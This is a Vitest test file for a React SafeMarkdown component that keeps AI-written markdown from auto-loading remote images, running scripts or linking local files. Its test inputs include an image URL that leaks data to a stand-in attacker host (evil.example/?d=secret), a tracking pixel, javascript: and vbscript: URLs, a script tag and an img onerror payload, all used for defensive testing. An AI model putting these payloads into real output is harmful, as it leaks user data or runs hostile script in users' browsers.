import React from "react"
import { renderToStaticMarkup } from "react-dom/server"
import { vi } from "vitest"
import { SafeMarkdown } from "./SafeMarkdown"

const render = (markdown: string, allowImages: boolean | "inline" = false) =>
  renderToStaticMarkup(
    <SafeMarkdown allowImages={allowImages}>{markdown}</SafeMarkdown>,
  )

describe("SafeMarkdown", () => {
  it("never renders images by default", () => {
    const html = render("![pixel](http://evil.example/track.png)")
    expect(html).not.toContain("<img")
    expect(html).not.toContain("track.png")
  })

  it("preserves literal image syntax in assistant code examples", () => {
    const html = render(
      "```md\n![sample](data:image/png;base64,AAAA)\n```",
      "inline",
    )

    expect(html).toContain("![sample](data:image/png;base64,AAAA)")
    expect(html).not.toContain("inline-image:")
  })

  it("renders images when allowImages and src is http(s)/data:image", () => {
    expect(render("![ok](https://example.com/a.png)", true)).toContain("<img")
    expect(render("![ok](data:image/png;base64,iVBORw0KGgo=)", true)).toContain(
      "<img",
    )
  })

  it.each([
    ["data:image/jpeg;base64,AAAA", "data:image/jpeg;base64,AAAA"],
    [
      "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7",
      "data:image/gif;base64,R0lGODlhAQABAIAAAAAAAP///yH5BAEAAAAALAAAAAABAAEAAAIBRAA7",
    ],
    ["data:image/webp;base64,UklGRg==", "data:image/webp;base64,UklGRg=="],
    ["DATA:IMAGE/PNG;BASE64,AbCd+12/=", "data:image/png;base64,AbCd+12/="],
  ] as const)(
    "renders allowlisted raster data URI %s normalized to %s",
    (input, expected) => {
      // Given
      const markdown = `![ok](${input})`

      // When
      const allowedHtml = render(markdown, true)
      const inlineHtml = render(markdown, "inline")

      // Then
      expect(allowedHtml).toContain(`<img src="${expected}" alt="ok"`)
      expect(inlineHtml).toContain(`<img src="${expected}" alt="ok"`)
    },
  )

  it.each([
    "data:image/svg+xml;base64,PHN2Zz48L3N2Zz4=",
    "data:image/svg+xml,<svg/>",
    "data:image/bmp;base64,AAAA",
    "data:image/x-icon;base64,AAAA",
    "data:image/png;charset=utf-8;base64,AAAA",
    "data:image/png;base64,",
    "data:image/png;base64,===",
    "data:image/png;base64,AA=AA",
    "data:image/png;base64,AAAA===",
    "data:image/png;base64,not!base64",
  ])("drops disallowed or malformed inline data URI %s", (uri) => {
    // Given
    const markdown = `![bad](${uri})`

    // When
    const allowedHtml = render(markdown, true)
    const inlineHtml = render(markdown, "inline")

    // Then
    expect(allowedHtml).toBe("<p></p>")
    expect(inlineHtml).toBe("<p></p>")
  })

  it("shows images a model sends inline, and only links the remote ones it writes", () => {
    // When
    const inline = render(
      "![chart](data:image/png;base64,iVBORw0KGgo=)",
      "inline",
    )
    const remote = render("![leak](https://evil.example/?d=secret)", "inline")

    // Then
    expect(inline).toContain("<img")
    expect(remote).not.toContain("<img")
    expect(remote).toContain('href="https://evil.example/?d=secret"')
    expect(remote).toContain("Image: leak (evil.example)")
    expect(remote).toContain('title="Not loaded automatically"')
  })

  it("renders a remote image inside a link as a span so the enclosing link handles clicks", () => {
    // Given
    const markdown =
      "[![badge](https://img.example/a.png)](https://docs.example/page)"

    // When
    const html = render(markdown, "inline")

    // Then
    expect(html.match(/<a\b/g)).toHaveLength(1)
    expect(html).toContain('href="https://docs.example/page"')
    expect(html).not.toContain('href="https://img.example/a.png"')
    expect(html).toContain(
      '<span title="Not loaded automatically" data-hook="markdown-remote-image">Image: badge (img.example)</span>',
    )
  })

  it("preserves the reply when a remote image URL is malformed", () => {
    // When
    const html = render("Before ![chart](https://) after **text**.", "inline")

    // Then
    expect(html).toContain("<span>chart</span>")
    expect(html).toContain("<strong>text</strong>")
    expect(html).not.toContain("href=")
  })

  it("names a local image a model writes, which the browser cannot load", () => {
    // When
    const path = render("![heat map](/tmp/out/heat%20map.png)", "inline")
    const url = render("![](file:///tmp/chart.png)", "inline")
    const script = render("![x](javascript:alert(1))", "inline")

    // Then
    expect(path).not.toContain("<img")
    expect(path).toContain("Image: heat map (heat map.png)")
    expect(url).toContain("Image (chart.png)")
    expect(script).toBe("<p></p>")
  })

  it("shows a model's link to a local file as text with its path, and keeps web and mail links", () => {
    // When
    const path = render("[Open the chart](/Users/me/chart.png)", "inline")
    const url = render("[notes](file:///tmp/notes.txt)", "inline")
    const winBackslashLink = render(
      "[Open CSV](C:\\Users\\alice\\Desktop\\export.csv)",
      "inline",
    )
    const winSlashLink = render(
      "[Open CSV](C:/Users/alice/Desktop/export.csv)",
      "inline",
    )
    const winImage = render(
      "![Chart](C:\\Users\\alice\\Desktop\\my%20chart.png)",
      "inline",
    )
    const malformedDirImage = render(
      "![Chart](/tmp/50%ad/my%20chart.png)",
      "inline",
    )
    const encodedSlashImage = render("![Chart](/tmp/a%2Fb.png)", "inline")
    const winMalformedImage = render(
      "![Chart](C:\\Users\\alice\\Desktop\\50%ad.png)",
      "inline",
    )
    const winRelativeImage = render(
      "![Chart](outputs\\2026\\chart.png)",
      "inline",
    )
    const winDotRelativeImage = render("![Chart](.\\out\\chart.png)", "inline")
    const winFileUrlImage = render(
      "![Chart](file:///C:\\Users\\alice\\Desktop\\my%20chart.png)",
      "inline",
    )
    const winUncImage = render(
      "![Chart](\\\\fileserver\\share\\reports\\chart.png)",
      "inline",
    )
    const posixEncodedBackslashImage = render(
      "![Chart](/tmp/a%5Cb.png)",
      "inline",
    )
    const web = render("[docs](https://questdb.com/docs)", "inline")
    const mail = render("[mail](mailto:support@example.com)", "inline")

    // Then
    expect(path).not.toContain("<a")
    expect(path).toContain('title="/Users/me/chart.png"')
    expect(path).toContain("Open the chart")
    expect(url).not.toContain("<a")
    expect(url).toContain('title="file:///tmp/notes.txt"')
    expect(winBackslashLink).not.toContain("<a")
    expect(winBackslashLink).toContain('data-hook="markdown-local-link"')
    expect(winBackslashLink).toContain(
      'title="C:\\Users\\alice\\Desktop\\export.csv"',
    )
    expect(winSlashLink).not.toContain("<a")
    expect(winSlashLink).toContain('data-hook="markdown-local-link"')
    expect(winSlashLink).toContain('title="C:/Users/alice/Desktop/export.csv"')
    expect(winImage).not.toContain("<img")
    expect(winImage).toContain('data-hook="markdown-local-image"')
    expect(winImage).toContain("Image: Chart (my chart.png)")
    expect(malformedDirImage).toContain("Image: Chart (my chart.png)")
    expect(encodedSlashImage).toContain("Image: Chart (a/b.png)")
    expect(winMalformedImage).toContain("Image: Chart (50%ad.png)")
    expect(winRelativeImage).toContain("Image: Chart (chart.png)")
    expect(winDotRelativeImage).toContain("Image: Chart (chart.png)")
    expect(winFileUrlImage).toContain("Image: Chart (my chart.png)")
    expect(winUncImage).toContain("Image: Chart (chart.png)")
    expect(posixEncodedBackslashImage).toContain("Image: Chart (a\\b.png)")
    expect(web).toContain('href="https://questdb.com/docs"')
    expect(mail).toContain('href="mailto:support@example.com"')
  })

  it("drops images with unsafe src even when images are allowed", () => {
    expect(render("![x](javascript:alert(1))", true)).not.toContain("<img")
    expect(render("![x](vbscript:msgbox(1))", true)).not.toContain("<img")
  })

  it("escapes raw HTML — no live script or event-handler element", () => {
    const html = render("<script>alert(1)</script>")
    // Raw HTML is escaped to inert text, never a live element.
    expect(html).not.toContain("<script")
    const imgHtml = render('<img src=x onerror="alert(1)">', true)
    // The raw <img> is escaped (rendered as text), not emitted as an element.
    expect(imgHtml).toContain("&lt;img")
    expect(imgHtml).not.toMatch(/<img[^>]*onerror/i)
  })

  it("opens http(s) links in a new tab with noopener noreferrer", () => {
    const html = render("[site](https://example.com)")
    expect(html).toContain('target="_blank"')
    expect(html).toContain('rel="noopener noreferrer"')
  })

  it("does not add target/rel to relative or anchor links", () => {
    const html = render("[here](#section)")
    expect(html).not.toContain('target="_blank"')
  })

  it.each([
    ["javascript:alert(1)", false],
    ["vbscript:msgbox", true],
    ["javascript:alert(1)", "inline"],
    ["file:///etc/hosts", false],
    ["vscode://file/x", false],
  ] as const)(
    "renders a %s link inert, without an href (allowImages: %s)",
    (url, allowImages) => {
      // When
      const html = render(`[call me](${url})`, allowImages)

      // Then a click does nothing: an empty href would reload the console
      expect(html).toMatch(/<a(?![^>]*\shref=)[^>]*>call me<\/a>/)
    },
  )

  it.each([false, true, "inline"] as const)(
    "keeps tel: links (allowImages: %s)",
    (allowImages) => {
      expect(render("[call](tel:+15551234)", allowImages)).toContain(
        'href="tel:+15551234"',
      )
    },
  )

  it("renders GFM tables by default", () => {
    const html = render("| a | b |\n| - | - |\n| 1 | 2 |")
    expect(html).toContain("<table")
  })

  it("does not expand inline images into backslash-escaped or entity-encoded placeholder prose", () => {
    // Given an inline image paired with markdown that decodes to legacy placeholder text
    const image = "data:image/png;base64,iVBORw0KGgo="
    const markdown = [
      `![chart](${image})`,
      "Escaped: inline\\-image:0:0",
      "Entity: inline&#45;image:0:0",
    ].join("\n\n")

    // When
    const html = render(markdown, "inline")

    // Then the image renders once and the decoded prose stays intact
    expect(html.split(image)).toHaveLength(2)
    expect(html).toContain("Escaped: inline-image:0:0")
    expect(html).toContain("Entity: inline-image:0:0")
  })

  it("restores each inline image at most once even if a key collides, and keeps rendering across rerenders", () => {
    // Given a deterministic nonce so escaped markdown manufactures the exact placeholder key
    const spy = vi
      .spyOn(globalThis.crypto, "getRandomValues")
      .mockImplementation((array) => {
        if (array instanceof Uint8Array) array.fill(0xab)
        return array
      })
    try {
      const image = "data:image/png;base64,iVBORw0KGgo="
      const collidedKey = `inline\\-image:${"ab".repeat(16)}:0:`
      const markdown = `![chart](${image})\n\n${collidedKey} ${collidedKey}`

      // When rendered twice (simulating a re-render with the same memoized plugin)
      const first = render(markdown, "inline")
      const second = render(markdown, "inline")

      // Then the image expands only once per render (no amplification)
      expect(first.split(image)).toHaveLength(2)
      expect(second.split(image)).toHaveLength(2)
      expect(first).toContain(`<img src="${image}" alt="chart"`)
    } finally {
      spy.mockRestore()
    }
  })
})
